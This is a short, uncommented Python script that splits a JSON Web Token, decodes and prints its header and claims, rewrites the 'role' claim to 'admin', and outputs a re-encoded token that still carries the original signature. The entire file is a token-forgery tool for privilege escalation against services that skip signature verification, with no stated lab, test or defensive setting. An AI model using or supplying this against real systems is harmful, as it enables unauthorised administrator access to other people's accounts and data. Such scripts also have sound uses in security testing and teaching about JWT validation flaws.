import base64
import json
import sys


def decode(part: str) -> dict:
    return json.loads(base64.urlsafe_b64decode(part + "=" * (-len(part) % 4)))


def encode(data: dict) -> str:
    return base64.urlsafe_b64encode(json.dumps(data).encode()).rstrip(b"=").decode()


header, payload, signature = sys.argv[1].split(".")
claims = decode(payload)
print("header :", decode(header), file=sys.stderr)
print("payload:", claims, file=sys.stderr)

claims["role"] = "admin"
print(f"{header}.{encode(claims)}.{signature}")
